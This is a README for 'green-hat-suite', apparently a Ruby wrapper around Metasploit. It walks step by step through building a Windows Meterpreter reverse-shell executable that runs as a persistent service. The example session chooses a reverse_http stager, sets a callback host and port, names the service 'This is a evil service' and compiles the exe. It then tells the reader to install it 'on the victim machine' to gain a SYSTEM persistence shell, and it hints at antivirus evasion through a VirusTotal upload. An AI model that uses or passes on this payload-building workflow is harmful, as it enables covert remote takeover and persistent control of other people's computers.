## Start green-hat-suite  
```
cd green-hat-suite
ruby greenhat.rb
```

![image](https://github.com/Green-m/green-hat-suite/blob/master/image/pic1.png)

```
Set other option if you have 
```

set other advanced option, its format is like below :

```
EnableStageEncoding=true StagerEncoder=x86/fnstenv_mov 
```

## Generate Meterpreter service 
```
************************************************************************
[*] windows/meterpreter/reverse_http			Windows Reverse HTTP Stager (wininet)
[*] windows/meterpreter/reverse_https			Windows Reverse HTTPS Stager (wininet)
[*] windows/meterpreter/reverse_tcp   			Reverse TCP Stager
[*] windows/meterpreter/reverse_tcp_dns			Reverse TCP Stager (DNS)
[*] windows/meterpreter/reverse_tcp_rc4			Reverse TCP Stager (RC4 Stage Encryption, Metasm)
[*] windows/meterpreter/reverse_tcp_rc4_dns		Reverse TCP Stager (RC4 Stage Encryption DNS, Metasm)
[*] windows/meterpreter/reverse_winhttp			Windows Reverse HTTP Stager (winhttp)
[*] windows/meterpreter/reverse_winhttps		Windows Reverse HTTPS Stager (winhttp)
[*] custom_payload					Load custom raw payload with file.
************************************************************************
[?] Choose payload:
windows/meterpreter/reverse_http
[?] Set reverse Host(Ip or DNS):
8.8.8.8
[?] Set reverse Port (default:5555):
3333
[?] Would you like it to be a service?(y/N)
y
[?] Set the service name: (default:Meterpreter)
Somebad
[?] Set the service display name: (default:Meterpreter Service)
This is a evil service.
[?] Set the service retry wait time: (default:5000, millisecond)
10000
[?] Set other option if you have (default:none):

[~] Retrieve shellcode from metasploit..
[*] Payload size: 1038 bytes
[*] Compiler be used is  mingw32
[~] Compiling Code To Exe..
[+] Success: Generate at /root/Desktop/green-hat-git/green-hat-suite/7537c1f911e7eb80.exe
[~] Cleaning tempfile..

```
On the victim machine, run the service exe by `install` parameter with UAC privilege, like this: 

`7537c1f911e7eb80.exe install`

Bingo! You will get a SYSTEM persistence shell.

## Other options

All the advanced options according to metasploit. 

![image](https://github.com/Green-m/green-hat-suite/blob/master/image/image.png) 

```
Payload advanced options (windows/meterpreter/reverse_tcp):

   Name                         Current Setting  Required  Description
   ----                         ---------------  --------  -----------
   AutoLoadStdapi               true             yes       Automatically load the Stdapi extension
   AutoRunScript                                 no        A script to run automatically on session creation.
   AutoSystemInfo               true             yes       Automatically capture system information on initialization.
   AutoVerifySession            true             yes       Automatically verify and drop invalid sessions
   AutoVerifySessionTimeout     30               no        Timeout period to wait for session validation to occur, in seconds
   EnableStageEncoding          false            no        Encode the second stage payload
   EnableUnicodeEncoding        false            yes       Automatically encode UTF-8 strings as hexadecimal
   HandlerSSLCert                                no        Path to a SSL certificate in unified PEM format, ignored for HTTP transports
   InitialAutoRunScript                          no        An initial script to run on session creation (before AutoRunScript)
   PayloadBindPort                               no        Port to bind reverse tcp socket to on target system.
   PayloadProcessCommandLine                     no        The displayed command line that will be used by the payload
   PayloadUUIDName                               no        A human-friendly name to reference this unique payload (requires tracking)
   PayloadUUIDRaw                                no        A hex string representing the raw 8-byte PUID value for the UUID
   PayloadUUIDSeed                               no        A string to use when generating the payload UUID (deterministic)
   PayloadUUIDTracking          false            yes       Whether or not to automatically register generated UUIDs
   PrependMigrate               false            yes       Spawns and runs shellcode in new process
   PrependMigrateProc                            no        Process to spawn and run shellcode in
   ReverseAllowProxy            false            yes       Allow reverse tcp even with Proxies specified. Connect back will NOT go through proxy but directly to LHOST
   ReverseListenerBindAddress                    no        The specific IP address to bind to on the local system
   ReverseListenerBindPort                       no        The port to bind to on the local system if different from LPORT
   ReverseListenerComm                           no        The specific communication channel to use for this listener
   ReverseListenerThreaded      false            yes       Handle every connection in a new thread (experimental)
   SessionCommunicationTimeout  300              no        The number of seconds of no activity before this session should be killed
   SessionExpirationTimeout     604800           no        The number of seconds before this session should be forcibly shut down
   SessionRetryTotal            3600             no        Number of seconds try reconnecting for on network failure
   SessionRetryWait             10               no        Number of seconds to wait between reconnect attempts
   StageEncoder                                  no        Encoder to use if EnableStageEncoding is set
   StageEncoderSaveRegisters                     no        Additional registers to preserve in the staged payload if EnableStageEncoding is set
   StageEncodingFallback        true             no        Fallback to no encoding if the selected StageEncoder is not compatible
   StagerRetryCount             10               no        The number of times the stager should retry if the first connect fails
   StagerRetryWait              5                no        Number of seconds to wait for the stager between reconnect attempts
   VERBOSE                      false            no        Enable detailed status messages
   WORKSPACE                                     no        Specify the workspace for this module

```


Run metasploit to find more details.  

Upload to virustotal   

![image](https://github.com/Green-m/green-hat-suite/blob/master/image/pic2.png)


Contact to me If you have any question .